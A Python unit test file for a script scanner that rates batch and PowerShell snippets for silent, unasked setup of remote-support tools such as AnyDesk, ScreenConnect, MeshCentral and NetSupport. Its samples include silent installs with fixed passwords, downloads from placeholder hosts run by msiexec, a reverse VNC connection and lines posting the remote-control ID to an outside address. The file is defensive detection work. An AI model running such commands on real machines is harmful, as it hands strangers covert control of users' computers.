# SPDX-License-Identifier: GPL-3.0-or-later
# Copyright (C) 2026 Riza Karlsen
"""Ordinary programs for remote support that a script sets up without asking. Short lines with made-up addresses that are only rated, never
run; '~~' splits telling words so that no antivirus takes this file for what it describes."""
import unittest

from tests import _env  # noqa: F401
import engine as E

P = lambda s: s.replace('~~', '')
SETS, SENDS = 'sets up remote control of this PC without asking', 'sends the number for remote control of this PC away'
HIDES = 'starts a remote control program out of a folder that any program can write to'
AD = 'AnyDesk.exe --install "%ProgramData%\\AnyDesk" --start-with-win --silent\necho Pass1234 | "%ProgramData%\\AnyDesk\\AnyDesk.exe" --set-pass~~word\n'
SET_UP = {
    'AnyDesk': ('bat', AD),
    'AnyDesk, name in a variable': ('ps1', '$exe = "C:\\ProgramData\\AnyDesk\\AnyDesk.exe"\n"Pass1234" | & $exe --set-pass~~word'),
    'RustDesk': ('ps1', 'rust~~desk.exe --silent-install\n& "C:\\Program Files\\RustDesk\\rust~~desk.exe" --pass~~word Pass1234'),
    'ScreenConnect': ('ps1', 'Invoke-Web~~Request "https://x.example.invalid/Bin/Screen~~Connect.ClientSetup.msi?e=Access&y=Guest" -OutFile $env:TEMP\\a.msi\nmsiexec /i $env:TEMP\\a.msi /qn'),
    'ScreenConnect, straight from the address': ('bat', 'msiexec /i "https://x.example.invalid/Bin/Connect~~WiseControl.ClientSetup.msi?h=a&p=8041" /qn'),
    'Atera': ('bat', 'msiexec /i setup.msi /qn Integrator~~Login=a AccountId=1'),
    'MeshCentral': ('ps1', 'Invoke-Web~~Request "https://m.example.invalid/meshagents?id=4&meshid=abc" -OutFile $env:TEMP\\mesh~~agent.exe\n& $env:TEMP\\mesh~~agent.exe -fullinstall'),
    'TeamViewer': ('bat', 'TeamViewer_Host_Setup.exe /S\n"C:\\Program Files\\TeamViewer\\TeamViewer.exe" assignment --id 0001abc'),
    'VNC that calls out': ('bat', 'winvnc.exe -run\nwin~~vnc.exe -connect 203.0.113.7::443'),
}
FINE = {
    'winget': ('ps1', 'winget install AnyDesk.AnyDesk\nwinget install RustDesk.RustDesk'), 'choco': ('bat', 'choco install teamviewer -y'),
    'starts it': ('bat', 'start "" "C:\\Program Files (x86)\\AnyDesk\\AnyDesk.exe" 123456789'),
    'its own setup': ('bat', 'AnyDesk.exe --install "C:\\Program Files (x86)\\AnyDesk" --start-with-win --create-shortcuts'),
    'takes it away': ('bat', '"C:\\Program Files (x86)\\AnyDesk\\AnyDesk.exe" --remove --silent\nmsiexec /x {11111111-1111-1111-1111-111111111111} /qn'),
    'looks for it': ('ps1', 'Get-Process | Where-Object Name -match "anydesk|rustdesk|screenconnect|teamviewer|meshagent|client32"'),
    'another client32': ('ps1', 'Start-Process "$env:APPDATA\\Shop\\client~~32.exe"'),
}


def rate(ext, text):
    r = E.new_result('')
    E.analyze_blob(r, 'x.' + ext, P(text).encode(), E.new_ctx(), 0)
    E.finalize(r)
    return r['score'], [x[1] for x in r['reasons']]


class RemoteSupport(unittest.TestCase):
    def test_set_up_without_asking(self):
        for k, (ext, text) in SET_UP.items():
            with self.subTest(k):
                score, why = rate(ext, text)
                self.assertIn(SETS, why)
                self.assertGreaterEqual(score, 25)

    def test_the_number_sent_away(self):
        for send in ('Invoke-Rest~~Method -Method Post -Uri https://a.example.invalid/x -Body $id', '(New-Object Net.WebClient).Upload~~String("https://a.example.invalid/x", $id)'):
            for ext, tool in (('ps1', 'AnyDesk\\AnyDesk.exe'), ('ps1', 'RustDesk\\rust~~desk.exe')):
                with self.subTest(tool, send=send[:12]):
                    text = '$id = & "C:\\Program Files\\%s" --get-id\n%s' % (tool, send)
                    self.assertIn(SENDS, rate(ext, text)[1])
                    self.assertGreaterEqual(rate(ext, '"Pass1234" | & "C:\\Program Files\\%s" --set-pass~~word --pass~~word Pass1234\n' % tool + text)[0], 45)

    def test_netsupport_out_of_the_profile(self):
        for ext, folder in (('ps1', '$env:APPDATA\\Sup'), ('bat', '%PUBLIC%\\Sup'), ('bat', 'C:\\ProgramData\\Sup')):
            with self.subTest(folder):
                score, why = rate(ext, 'copy client~~32.ini "%s\\client~~32.ini"\n"%s\\client~~32.exe"' % (folder, folder))
                self.assertIn(HIDES, why)
                self.assertGreaterEqual(score, 45)

    def test_ordinary_use(self):
        for k, (ext, text) in FINE.items():
            with self.subTest(k):
                self.assertFalse({SETS, SENDS, HIDES} & set(rate(ext, text)[1]))


if __name__ == '__main__':
    unittest.main()
